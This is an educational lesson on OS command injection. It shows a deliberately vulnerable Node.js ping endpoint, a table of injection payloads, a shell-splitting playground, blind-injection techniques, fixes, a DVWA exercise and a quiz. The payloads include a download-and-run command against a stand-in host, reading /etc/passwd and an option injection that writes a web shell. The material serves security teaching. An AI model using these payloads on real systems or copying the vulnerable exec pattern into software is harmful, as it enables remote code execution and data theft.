---
title: OS Command Injection
minutes: 20
---

Some features run a program on the server: ping a host, convert an image, generate a PDF, unzip an upload. If user input is pasted into a **shell command**, the attacker can add commands of their own, and run them as the web server's user. It's usually the most severe bug you can find: full **remote code execution** (RCE).

## How it happens

```js
// ❌ A "network diagnostics" page
const { exec } = require('node:child_process');
app.get('/ping', (req, res) => {
  exec(`ping -c 1 ${req.query.host}`, (err, stdout) => res.type('text').send(stdout));
});
```

`exec` hands the whole string to `/bin/sh`, which treats several characters as instructions:

| Input | What the shell runs |
| --- | --- |
| `8.8.8.8; id` | `ping`, then `id` |
| `8.8.8.8 && cat /etc/passwd` | `cat` if ping succeeds |
| `x \|\| whoami` | `whoami` if ping fails |
| `8.8.8.8 \| ls -la` | `ls`, with ping's output as its input |
| `$(curl evil.example/x.sh \| sh)` | Downloads and runs a script |
| `` `id` `` | Command substitution, older syntax |
| `8.8.8.8%0aid` | A newline is a command separator too |

```playground How the shell splits a command
--- js
// A tiny model of how /bin/sh reads the command string the server builds.
const SEPARATORS = /(\|\||&&|;|\||\n)/;
function whatRuns(userInput) {
  const cmd = `ping -c 1 ${userInput}`;
  const parts = cmd.split(SEPARATORS).filter((p) => p.trim() && !SEPARATORS.test(p));
  const subs = [...cmd.matchAll(/\$\(([^)]*)\)|`([^`]*)`/g)].map((m) => m[1] ?? m[2]);
  return { cmd, commands: [...subs, ...parts.map((p) => p.trim())] };
}
for (const input of ['8.8.8.8', '8.8.8.8; id', 'x || whoami', '8.8.8.8 | cat /etc/passwd', '$(curl -s evil.example/x | sh)', '8.8.8.8\nuname -a']) {
  const { cmd, commands } = whatRuns(input);
  console.log(JSON.stringify(cmd), '\n   runs:', commands.map((c) => `[${c}]`).join(' '));
}
```

## Blind command injection

Often the output isn't returned. Confirm execution another way:

- **Time:** `; sleep 5` and see if the response takes 5 seconds longer.
- **Out-of-band:** `; nslookup yourid.oast.example` with a DNS/HTTP catcher like Burp Collaborator or [interactsh](https://github.com/projectdiscovery/interactsh), and see if a lookup arrives.
- **Write a file** somewhere you can read it, like the web root.

## Where it hides

Command injection is rarer than SQLi but turns up in the same places again and again: image and video processing (ImageMagick, ffmpeg), PDF generation, archive handling, git operations, backup and "export" features, network tools in admin panels and routers, and anything with `shell=True`, `system()`, `popen()`, backticks or `exec()`.

## The fix

**1. Don't use a shell at all.** Most languages can run a program with an **array of arguments**. There's no shell to interpret `;` or `$()`, so they're just characters in an argument:

```js
// ✅ Node: execFile / spawn with an argument array, no shell
const { execFile } = require('node:child_process');
execFile('ping', ['-c', '1', host], (err, stdout) => …);
```

```python
# ✅ Python: a list, and shell=False (the default)
subprocess.run(["ping", "-c", "1", host], capture_output=True, timeout=5)

# ❌ never:
subprocess.run(f"ping -c 1 {host}", shell=True)
os.system("ping -c 1 " + host)
```

**2. Validate the input strictly anyway.** Without a shell, an attacker can still inject **options**: a "host" of `-f` or `--output=/var/www/shell.php` is passed straight to the program as a flag. Allowlist the format (a hostname regex or `net.isIP()`), and use `--` to end option parsing where the program supports it:

```js
if (!net.isIP(host) && !/^[a-z0-9.-]{1,253}$/i.test(host)) return res.status(400).end();
execFile('ping', ['-c', '1', '--', host], …);
```

**3. Better still, use a library instead of a program.** A DNS lookup with `dns.promises.lookup()`, image resizing with `sharp`, zip handling with a library: no process, no injection.

**4. Least privilege.** Run the app as an unprivileged user in a container, so even a successful injection gets as little as possible.

:::warning Escaping functions
`shlex.quote()` (Python) and `escapeshellarg()` (PHP) work when used correctly on every argument, but they're easy to misuse (quoting the whole command instead of each argument, or mixing with other shells). Prefer argument arrays, which have no escaping to get wrong.
:::

:::exercise Command injection in DVWA
At **Low**, use the *Command Injection* page to read `/etc/passwd`. At **Medium**, read the source to see what's blocked, and find a separator that isn't. At **High**, look very carefully at the blocklist: one entry has a subtle mistake. Then write down how you'd fix it properly.
:::

```quiz
? Why is execFile('ping', ['-c', '1', host]) safer than exec(`ping -c 1 ${host}`)?
+ No shell is involved, so ; | && and $() in the host are just characters in one argument
- execFile escapes dangerous characters automatically
- It runs faster
> The shell is what gives those characters meaning. Remove the shell, remove the injection.

? The output of the command isn't shown to the user. How can a tester confirm injection?
- They can't
+ Use a time delay like sleep 5, or make the server do a DNS lookup to a domain the tester controls
- Look at the HTTP status code only
> Timing and out-of-band interactions are the standard ways to prove blind injection.

? Even with an argument array, why validate the host strictly?
+ An input like --output=/var/www/x.php can still be read as an option by the program
- Argument arrays don't work on Linux
- It isn't needed
> This is argument (or option) injection: no shell needed.
```
